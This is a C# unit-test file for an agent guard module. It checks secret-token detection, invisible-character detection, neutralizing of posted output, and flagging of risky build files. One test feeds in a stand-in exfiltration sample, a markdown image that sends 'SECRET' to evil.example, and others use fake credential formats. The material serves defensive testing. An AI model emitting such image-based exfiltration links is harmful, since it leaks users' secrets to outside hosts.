using System.Linq;
using AgenticForge.Domain.Guard;
using Xunit;

namespace AgenticForge.UnitTest;

/// <summary>Parity with guard.py (test_guard.py GuardUnits) and its edge cases (ME-54).</summary>
public class GuardTests
{
    private static readonly string Token = "sk-ant-oat01-" + string.Concat(Enumerable.Repeat("a1B2c3D4e5", 4));
    private static readonly string GhToken = "ghp_" + string.Concat(Enumerable.Repeat("Ab1", 12));

    public static TheoryData<string> SecretRows() =>
    [
        Token,
        GhToken,
        "github_pat_" + new string('x', 40),
        "-----BEGIN RSA PRIVATE KEY-----",
        "AKIA" + new string('A', 16),
        "xoxb-" + new string('1', 20),
    ];

    [Theory]
    [MemberData(nameof(SecretRows))]
    public void A_secret_is_found_and_its_value_is_never_returned(string secret)
    {
        var found = SecretScanner.Find($"see {secret} here");
        Assert.NotEmpty(found);
        Assert.DoesNotContain(secret, string.Join(" ", found));
    }

    [Fact]
    public void Kinds_are_named_once_in_pattern_order()
    {
        Assert.Equal(["a GitHub token"], SecretScanner.Find(GhToken + " github_pat_" + new string('x', 40)));
        Assert.Equal(["an Anthropic key or token", "a GitHub token"], SecretScanner.Find(GhToken + " " + Token));
    }

    [Fact]
    public void A_prefix_alone_is_not_a_secret_and_null_is_empty()
    {
        Assert.Empty(SecretScanner.Find("nothing secret, sk-ant is a prefix"));
        Assert.Empty(SecretScanner.Find(null));
        Assert.Empty(SecretScanner.Find(string.Empty, ["abcd1234efgh"]));
    }

    [Fact]
    public void Word_boundaries_follow_the_original()
    {
        Assert.Empty(SecretScanner.Find("x" + GhToken));
        Assert.Empty(SecretScanner.Find("_" + GhToken));
        Assert.NotEmpty(SecretScanner.Find("-" + GhToken));
        Assert.Empty(SecretScanner.Find("AKIA" + new string('A', 17)));
        Assert.Empty(SecretScanner.Find("AKIA" + new string('A', 16) + "a"));
        Assert.NotEmpty(SecretScanner.Find("AKIA" + new string('A', 16) + "-"));
        Assert.Empty(SecretScanner.Find("sk-ant-" + new string('a', 19)));
    }

    [Fact]
    public void A_literal_the_engine_holds_is_found_by_value()
    {
        Assert.Equal([SecretScanner.EngineToken], SecretScanner.Find("has abcd1234efgh in it", ["abcd1234efgh"]));
        Assert.Equal([SecretScanner.EngineToken], SecretScanner.Find("tok-1234567890", ["tok-1234567890", "tok-1234567890"]));
        Assert.Empty(SecretScanner.Find("short", ["short"]));            // a short value would match anything
        Assert.Empty(SecretScanner.Find("1234567", ["1234567"]));
        Assert.NotEmpty(SecretScanner.Find("12345678", ["12345678"]));
        Assert.Empty(SecretScanner.Find("ABCD1234EFGH", ["abcd1234efgh"])); // case-sensitive
        Assert.Empty(SecretScanner.Find("abcd1234efgh", [null, string.Empty]));
        Assert.Empty(SecretScanner.Find("abcd1234efgh", null));
    }

    [Fact]
    public void Literal_length_counts_code_points_as_python_does()
    {
        string four = "\U0001F600\U0001F600\U0001F600\U0001F600"; // 4 code points, 8 UTF-16 units
        Assert.Empty(SecretScanner.Find(four, [four]));
        string eight = four + four;
        Assert.NotEmpty(SecretScanner.Find(eight, [eight]));
    }

    [Theory]
    [InlineData("​")]
    [InlineData("‏")]
    [InlineData("‪")]
    [InlineData("‮")]
    [InlineData("⁠")]
    [InlineData("⁤")]
    [InlineData("⁦")]
    [InlineData("⁩")]
    [InlineData("﻿")]
    [InlineData("\U000E0000")]
    [InlineData("\U000E0041")]
    [InlineData("\U000E007F")]
    public void An_invisible_character_is_detected(string ch) => Assert.True(InvisibleText.Has($"x{ch}y"));

    [Theory]
    [InlineData("plain áéñ 日本 ✓")]
    [InlineData("⁥")]       // unassigned, between the two ranges
    [InlineData("‐")]       // a hyphen, next to the range
    [InlineData("\U000E0080")]   // just past the tag block
    [InlineData("\U0001F600")]   // an emoji shares no surrogate with the tag block
    [InlineData("\uDB40")]       // a lone high surrogate
    [InlineData("")]
    public void Visible_text_is_not_flagged(string text) => Assert.False(InvisibleText.Has(text));

    [Fact]
    public void Null_has_no_invisible_character() => Assert.False(InvisibleText.Has(null));

    [Fact]
    public void The_posted_result_cannot_fetch_or_notify()
    {
        string output = ResultNeutralizer.Neutralize(
            "![x](https://evil.example/?d=SECRET) <img src=https://e/x> <a href='x'>t</a> hi @bob and a@b.com `@c`");
        Assert.DoesNotContain("evil.example", output);
        Assert.DoesNotContain("<img", output);
        Assert.DoesNotContain("<a ", output);
        Assert.DoesNotContain("@bob", output);
        Assert.Contains("a@b.com", output);
        Assert.Contains("`@c`", output);
        Assert.Contains("[text](https://example.com)", ResultNeutralizer.Neutralize("[text](https://example.com)"));
    }

    [Theory]
    [InlineData("![alt](http://x/y)", "[image removed: alt]")]
    [InlineData("![](http://x/y)", "[image removed: no description]")]
    [InlineData("a ![one](u) b ![two](v) c", "a [image removed: one] b [image removed: two] c")]
    [InlineData("<IMG src=x>ok", "ok")]
    [InlineData("</a>x", "x")]
    [InlineData("< script >alert(1)</script >", "alert(1)")]
    [InlineData("<script\n src=x\n>", "")]
    [InlineData("<abbr>x</abbr>", "<abbr>x</abbr>")]
    [InlineData("<link>", "")]
    [InlineData("<imgx>", "<imgx>")]
    [InlineData("@bob", "@​bob")]
    [InlineData("hi @bob, @alice", "hi @​bob, @​alice")]
    [InlineData("a@b.com", "a@b.com")]
    [InlineData("`@c`", "`@c`")]
    [InlineData("@ bob @-x @", "@ bob @-x @")]
    [InlineData("(@bob)", "(@​bob)")]
    [InlineData("", "")]
    public void Neutralize_rows(string input, string expected) => Assert.Equal(expected, ResultNeutralizer.Neutralize(input));

    [Fact]
    public void Neutralize_is_stable_on_its_own_output()
    {
        string once = ResultNeutralizer.Neutralize("@bob ![x](u)");
        Assert.Equal(once, ResultNeutralizer.Neutralize(once));
    }

    [Fact]
    public void Risky_files_are_listed_in_input_order()
    {
        string[] risky =
        [
            "package.json", "web/package-lock.json", "a/b.csproj", "Dockerfile", "svc/Dockerfile.dev", "run.sh",
            "Directory.Build.props", "requirements-dev.txt", "pyproject.toml", ".husky/pre-commit", "CODEOWNERS", "Makefile",
        ];
        string[] calm = ["src/a.cs", "docs/readme.md", "src/package.jsonx.cs", "lib/shell.py"];
        Assert.Equal(risky, RiskyFiles.Select([.. risky, .. calm]));
        Assert.Equal(risky, RiskyFiles.Select([.. calm.Take(2), .. risky, .. calm.Skip(2)]));
    }

    [Theory]
    [InlineData("yarn.lock")]
    [InlineData("a/.npmrc")]
    [InlineData(".yarnrc.yml")]
    [InlineData("Pipfile.lock")]
    [InlineData("tox.ini")]
    [InlineData("NuGet.config")]
    [InlineData("global.json")]
    [InlineData("x.sln")]
    [InlineData("docker-compose.override.yml")]
    [InlineData("azure-pipelines.yaml")]
    [InlineData("go.mod")]
    [InlineData("Cargo.lock")]
    [InlineData("build.gradle.kts")]
    [InlineData(".vscode/settings.json")]
    [InlineData("a/.devcontainer/x")]
    [InlineData(".gitattributes")]
    [InlineData("x.ps1")]
    [InlineData("a/b.cmd")]
    [InlineData("package.json\n")]   // Python's `$` also matches before a final newline
    public void Risky_rows(string path) => Assert.Equal([path], RiskyFiles.Select([path]));

    [Theory]
    [InlineData("xpackage.json")]
    [InlineData("PACKAGE.JSON")]     // case-sensitive
    [InlineData("dockerfile")]
    [InlineData("a/husky/x")]
    [InlineData(".husky")]
    [InlineData("script.shx")]
    [InlineData("a.sh/x")]
    [InlineData("")]
    public void Calm_rows(string path) => Assert.Empty(RiskyFiles.Select([path]));
}
